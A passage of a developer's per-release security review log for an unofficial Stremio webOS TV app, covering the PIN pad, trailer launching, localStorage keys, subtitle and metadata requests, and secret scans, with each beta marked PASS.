- **SEC-B3-6 - info - tester:** `diag-tiles.mjs` prints `nameLen`, `trimmedNameLen` and per-tile match counts for the configured profile name, and the label word if it is `Admin`, `Master` and so on. That is a property of the secret, not the value. It is not in git or in results. Fix: drop `nameLen` and `trimmedNameLen`, or do not commit or paste that output.
- **SEC-B3-7 - info:** the Rust crates linked into `core.wasm` carry MIT and Apache-2.0 licences that require notices. Only the npm wrapper is listed, which is unchanged from beta.2 (the WASM was already inline). Fix, before a public release: add the output of `cargo about` or `cargo license` for the pinned `stremio-core` tag.
- **SEC-B3-8 - info - tester:** CDP through `ares-inspect` is plain `ws://TV:port`, so the PIN digits cross the home LAN unencrypted during an SR-11 run. It is the same exposure as any dev-mode session. Fix: none needed. Only run SR-11 on a trusted network, and keep the inspector closed otherwise.

### Verdict

**PASS.** There is no high or medium finding, so nothing blocks the beta.3 release. SEC-B3-1 and SEC-B3-5 are cheap hardening and best done before the final 1.3.0.

Before committing the untracked `tools/perf/results/tv-b3-*.json` and logs, re-run the scanner, because the Tester is still producing files. The ones present now are clean.

## Beta.4 / beta.5 review

Scope: the app ID change (beta.4) and its revert (beta.5), the on-screen PIN pad (`src/ui/pinpad.ts`, beta.5), the version bump to 1.3.1 and the Homebrew Channel files (`homebrew/`, `tools/homebrew-manifest.mjs`).

- **App ID.** beta.4 briefly used `io.github.jonathanmercutio2013.stremioenhancedtv`; beta.5 goes back to `io.unofficial.stremioenhancedtv` at the owner's request, so existing installs update in place. The service still accepts calls only from the app's own ID (`isCallerAllowed`, unit-tested with the `.evil` suffix and prefix cases).
- **PIN pad.**
  - The PIN digits never leave Stremio's own field. The pad writes them into the PIN `<input>` the way typing would: the native value setter, then an `input` event. Stremio's onChange then keeps digits only (max 4) and still decides when the PIN is complete and checks it.
  - The pad keeps no copy of the PIN: nothing is logged, stored, or sent anywhere.
  - Plugins can read the field exactly as before; this neither adds nor removes exposure.
  - The field is made `readonly` with `inputmode=none`. Its value stays controlled by React, and Stremio's PIN logic is not patched.
  - The pad's buttons are plain `<button type="button">` elements with fixed labels and no markup from data.
- **Homebrew Channel files.**
  - `homebrew/manifest.json` and `homebrew/apps.json` hold public URLs and the release IPK's sha256 only.
  - `full_description.html` is static, hand-written text.
  - The IPK is downloaded from the GitHub release and checked against that sha256 by Homebrew Channel.
- **Secrets.** The secret scan finds no values from the local secrets file in the repo or the IPK. The only hits are the public GitHub username (repository URLs) and the common 4-letter word noted before, found in upstream code.

**PASS.** No new finding.

## Beta.6 review

Scope: the profile picker styling (`TV_CSS` in `src/ui/styles.ts`), the picker's remote hint (`src/ui/profiles.ts`), the version bump to 1.3.2 and the regenerated Homebrew files.

- **Picker styling.** CSS only: sizes, a `::before` ring around the avatar and `overflow: visible` on the tile and its avatar wrapper. No selector depends on profile data; the hashed class names are guarded by `tools/check-build.mjs`. Locked profiles never get the highlight.
- **Remote hint.** One `<div>` with fixed text (Spanish or English), set through `textContent`, never `innerHTML`. To choose the language it reads only `settings.interfaceLanguage` from Stremio's `profile` entry in localStorage, then `navigator.language`. It reads no names, PINs or tokens, and stores, logs or sends nothing.
- **Focus behaviour.** Unchanged: the same autofocus rules as beta.3 (the selected profile if not locked, else the first unlocked). The click on a tile is still Stremio's own handler.
- **Secrets.** The secret scan finds no values from the local secrets file in the repo or the IPK (see TEST_REPORT §12).

**PASS.** No new finding.

## beta.7 review

Scope: CSS in `TV_CSS`, two DOM attributes set by `profiles.ts` (`data-etv-title` and `data-etv-pin`; constant strings, not user data), and a static delete-key SVG in `pinpad.ts` parsed with `staticHtml` (static, trusted markup only).

- No new network access, storage, permissions or service calls.
- The picker hides Stremio's Log out button only visually. Log out is still in Settings and in the profile menu.
- Screenshots are taken in guest mode with example profile names. They contain no account data.

Result: PASS.

## beta.8 review

Scope: CSS colour changes and regenerated app icons (`tools/make-icons.py`). No code-path, network, storage or permission changes. Result: PASS.

## beta.9 review

Scope: CSS changes; the html class `etv-picker`; a hold-OK handler on posters (a keydown/keyup pair that clicks Stremio's own menu button); a hint text in a data attribute. Nothing on the network, in storage or in permissions changed. The hint text is fixed and set with setAttribute, never as HTML. Result: PASS.

## beta.10 review

Scope: the poster-menu handling in keys.ts.
- It adds a "Play" button, cloned from Stremio's own option. Its label is fixed text set with textContent. It clicks the poster's own link.
- It closes the menu with synthetic pointer events on Stremio's layer.

Nothing on the network, in storage or in permissions changed. Result: PASS.

## beta.11 review

Scope:
- The hold-OK code was removed.
- New `src/ui/streaminfo.ts`. It reads the visible text of a source row (`innerText`) and builds the card with `textContent` only, never as HTML. It sends nothing over the network and stores nothing.
- CSS hides buttons.

The playback links (`href`) of the rows are never read. Result: PASS.

## beta.12 review

**Trailer (new `src/ui/trailer.ts`)**
- This is the only place the app opens another app: a `luna://com.webos.applicationManager/launch` of `youtube.leanback.v4` (SPEC R-SB6a).
- The only data passed is a YouTube video id that matches `^[A-Za-z0-9_-]{11}$`. It comes from the trailer link's own stream (`#/player/<stream>`) and goes into a fixed `https://www.youtube.com/tv?v=` URL. No URL from an addon is passed through.
- It runs only on a click on the detail page's Trailer button, or on a route to a YouTube trailer stream. Off webOS, or if the launch fails, the existing external-link notice is shown.
- `check-build` R-SB6 now fails if `applicationManager` appears more than once, or without the YouTube app id. `com.webos.app.browser` is still forbidden.
- The CSP is unchanged. YouTube's iframe API stays blocked, as it should, because it would run with the app's session.

**Detail page**
- CSS hides some buttons and makes the IMDb rating and genre links non-interactive on the TV.
- `focusables()` skips those links.

Result: PASS.

## beta.13 review

**Trailer**
- The YouTube app launch from beta.12 is removed. `enhanced-tv.js` again has no `applicationManager` and no `com.webos.app.browser`.
- `check-build` R-SB6 and the static check AC-SB8a are back to their strict form.
- The Trailer button shows the existing external-link notice (QR) for `https://www.youtube.com/watch?v=<id>`. The id is checked against `^[A-Za-z0-9_-]{11}$`.

**Other changes**
- Like and Love are visible again. They are Stremio's own account ratings, `MetaDetails/Rate` in stremio-core.
- Back on a movie page with focus in the source list moves focus to the movie's buttons and hides the info card. It is local UI only.

Result: PASS.

## beta.14 review

- CSS only, plus one more selector in `INFO_ONLY` (genre pills in the side panel).
- No new code paths, network or storage.

Result: PASS.

## beta.15 review

New `src/ui/codecfilter.ts`:
- It reads the visible text of source rows, never the `href`, and hides rows with a `data-etv-hide` attribute through CSS. Nothing is removed and the addon is not changed.
- The note is built with `textContent`.
- The TV year comes from the existing `deviceInfo()` call (`sdkVersion`), or from the Chromium version.
- The `localStorage enhancedtv.codecYear` override only changes what is displayed.

Scrollbar CSS only. No network or storage changes.

Result: PASS.

## beta.16 review

- **`deviceInfo()`** also reads the documented `UHD` key of `getSystemInfo`.
- **Ordering** uses CSS `order` on rows the app renders. No DOM moves, no network, no storage.
- **Addons section:** hidden with CSS only. The route still works for deep links.

Result: PASS.

## beta.17 review

New `src/ui/ficha.ts`:
- **Data:** read from Stremio's own `meta_details` state.
- **Network:** for IMDb ids only, one `fetch` to `https://v3-cinemeta.strem.io/meta/<type>/<tt-id>.json` (Stremio's public metadata service). It is sent with `credentials: 'omit'` and `no-referrer`, has a 6 s timeout, and only the id is sent. It is never sent to the addon that served the meta, whose URL can carry user config.
- **Rendering:** everything is built with `textContent`. Images are used only when they are `https:` URLs from the meta, and the background URL is stripped of quotes, backslashes and newlines.
- **Placement:** the card is a modal in the existing overlay stack. Back and Escape close it.

`keys.ts`: Up and Down scroll a focused `[data-etv-scroll]` box inside a modal before focus moves.

Result: PASS.

## beta.18 review

Display-only changes in `src/ui/ficha.ts`:
- **Age pills:** they are marked with a data attribute and hidden with CSS. Nothing in Stremio's DOM is removed.
- **Age badge:** it is built with `textContent`.
- **See more:** it now always shows on detail pages.

There are no new network requests or permissions.

Result: PASS.

## beta.19 review

Only CSS and layout changed (`styles.ts`, plus the card's header markup in `ficha.ts`). Nothing new reads data, makes network requests or needs permissions.

Result: PASS.

## beta.32 review

- `src/ui/keys.ts` only moves the focus after one of Stremio's overlays closes. No new network requests, stored data or permissions.

Result: PASS.

## beta.31 review

- **P21** listens to a window event (`etv-seek`) that only moves the playback position, within the limits of the video. There are no new network requests, stored data or permissions.

Result: PASS.

## beta.30 review

- **P20** writes `localStorage['enhancedtv.tracks']`: account id, title and episode ids, and for each the subtitle's name, its addon's own id, language, delay, the video's file name and the audio track. No link and no addon URL is stored (checked by `beta30-subtitles` L4). It stays on the TV: nothing sends or logs it.
- The stored text is only compared with the addons' lists; it is never rendered or used as a URL. Damaged data counts as empty.
- Nothing new makes network requests or needs permissions.

Result: PASS.

## beta.29 review

- **P19** reads `localStorage['streams']` through P17's existing reader (in place, nothing written, sent or logged) and the core's `streaming_server` state. It only chooses among links the core and the addons already provide; it builds no URL.
- **Player message:** fixed text, no data in it.
- Nothing new makes network requests or needs permissions.

Result: PASS.

## beta.28 review

- **P18** changes only how element positions are scaled: a hidden 10 px probe element is added to the page and removed once, to measure. Nothing is stored or sent.
- **`styles.ts`:** CSS only.
- Nothing new reads data, makes network requests or needs permissions.

Result: PASS.

## beta.27 review

Only focus handling (`keys.ts`: one timer per title page that focuses an existing button) and CSS (`styles.ts`) changed. Nothing new reads or stores data, makes network requests or needs permissions.

Result: PASS.

## beta.26 review

- **What P17 reads.**
  - It reads `localStorage['streams']`, the core's own saved last streams on this TV, in place.
  - Nothing is written, sent or logged.
  - A parse error or an unexpected shape returns the list unchanged.
- **What it changes.** It copies one stream object of today's list with `lastUsed: true`. URLs are not touched.
- **Which links play.** A recovered source plays today's link from the addon. The fallbacks play links the core built: its continue-watching deep link, or a stream already in the list.
- **New requests.** None.

## beta.25 review

- **`src/ui/imgsize.ts`** wraps `Element.prototype.setAttribute` (for `<img src>` only) and the `HTMLImageElement` `src` setter.
  - It changes one thing: the path segment `/t/p/original/` of an https URL becomes `/t/p/w1280/`. The host, the query and the rest of the URL stay as they are, so no new host is contacted.
  - The original URL is kept in `data-etv-orig-src` and restored once if the smaller image fails.
  - Any error leaves the value untouched.
- **P16:** with no inline WASM, the core worker gets the early `WebAssembly.Module` or the bytes of the packaged `enhanced-tv/core.wasm`, read by XHR from the app's own folder. Nothing is loaded from the network, and the CSP is unchanged.
- **Rescue copy:** `enhanced-tv/core-wasm.js` sets one global with the base64 of the same WASM. It is loaded only when the XHR of `core.wasm` fails; the global is deleted right after use. `check-build` asserts that it decodes byte-identical to the pinned `core.wasm` and that `index.html` never loads it.

Result: PASS.

## beta.24 review

- **Focus restore (`keys.ts`):** keeps, in memory only, the last focused link, row title and position per list page. Nothing is stored, and there are no network requests.
- **Icon:** new PNG artwork drawn by `tools/make-icons.py`; the loading screen loads the bundled `largeIcon.png`.
- **Stremio patch P15:** changes one Spanish text in the bundled translations (`Board`: "Inicio").
- **Unchanged:** permissions, addons and accounts.

Result: PASS.

## beta.23 review

- **Upstream 1.3.1 security fix** (an allowlist of mpv commands and properties a plugin may use): the TV app was already safe. Its plugin player shim only accepts pause, time-pos, volume, mute and speed, and seek, cycle pause and stop; everything else is a logged no-op.
- **Update notice:** it now stores one value, `enhancedtv.updateSkip`, the version number the user chose not to see again.
- **Unchanged:** same requests as before (the upstream version file, and the release notes only when there is an update); permissions, addons and accounts.

Result: PASS.

## beta.22 review

- **Codec scan:** `tvpick.ts` asks the TV's media pipeline which codecs it decodes (`MediaSource.isTypeSupported`). This is local, with no network request.
- **Data read and kept:** it reads the text each addon already shows for a source. The only thing stored is the selector choice (`enhancedtv.streamsPick`, `ETV_TV` or `ALL`).
- **Stremio patch P14:** it only filters and sorts the sources already in the core state, and calls the Enhanced function inside try/catch. Sources that open a web page are never recommended.
- **Unchanged:** permissions, addons and accounts.

Result: PASS.

## beta.21 review

CSS focus styles, plus a layout fit in `ficha.ts` (reads element sizes, sets the description's line clamp). There are no new data, network requests, storage or permissions.

Result: PASS.

## beta.20 review

CSS only: focus opacity and glow. There are no new data, network requests or permissions.

Result: PASS.

## beta.34 review

- **Gemini key:** entered by the viewer in Settings (never shown again, only its last 4 characters), kept in localStorage (`enhancedtv.geminiKey`) on the TV, sent only in the `x-goog-api-key` header to `generativelanguage.googleapis.com` over HTTPS, never in a URL and never logged. It is not in the repository, the IPK or the diagnostics. As with every localStorage value, an installed community plugin could read it: the setting text says it is the viewer's own key, and a free key without billing is recommended.
- **What is sent to Google:** only the English subtitle lines being translated. No account data, no stream URL, no title name.
- **Translated text** comes back as JSON, must have exactly the number of lines asked for, and is shown through the same subtitle renderer as any addon subtitle (text, not HTML).
- **P24** wraps one promise; any error in our function falls back to the original text. **P22** only selects a subtitle id that already exists in the menu, and never one over a choice made by hand.

Result: PASS.

## beta.33 review

- `src/ui/subsync.ts` is pure computation. `src/ui/player.ts` reads the OpenSubtitles addon's own subtitle list (same URL the core already uses, only for the release names) and the subtitle files the core already lists. Nothing is sent anywhere else, nothing is stored, no new permissions. Subtitle text stays text (the existing parser strips tags).
- `src/ui/mkv.ts` (P23 and the file reference): range requests only to the URL being played (the same server the player streams from), `credentials: 'omit'`, 20 s time limit, aborted at once if the server answers without `206`, a body longer than asked is refused, the index read is capped at 16 MiB. The parser bounds-checks every read (a cut or hostile header gives `null`, never a throw past the caller). Nothing is stored; the stream URL is never logged.

Result: PASS.

## beta.35 review

- `related.ts`: only the title's IMDb id (validated `tt\d{5,10}`) leaves the TV, to query.wikidata.org and v3-cinemeta.strem.io (or the own server). All text is set with textContent; images only from https URLs (anything else falls back to metahub by IMDb id); navigation only to `#/detail/(movie|series)/tt…` built from validated ids. Requests use `credentials: 'omit'`, no referrer, time limits.
- `cloud.ts`: off by default. The address must be https; the key is kept in localStorage (same exposure as the Gemini key: plugins could read it) and sent only to that address in a header. Sent: the key, the IMDb id, and the translated subtitle with the title id. No account data, no stream URLs.
- The server (separate project, not in this repository's build) checks the key in constant time, rate-limits per IP, and keeps the TMDB token as a Worker secret; it never reaches the TV.

Result: PASS.
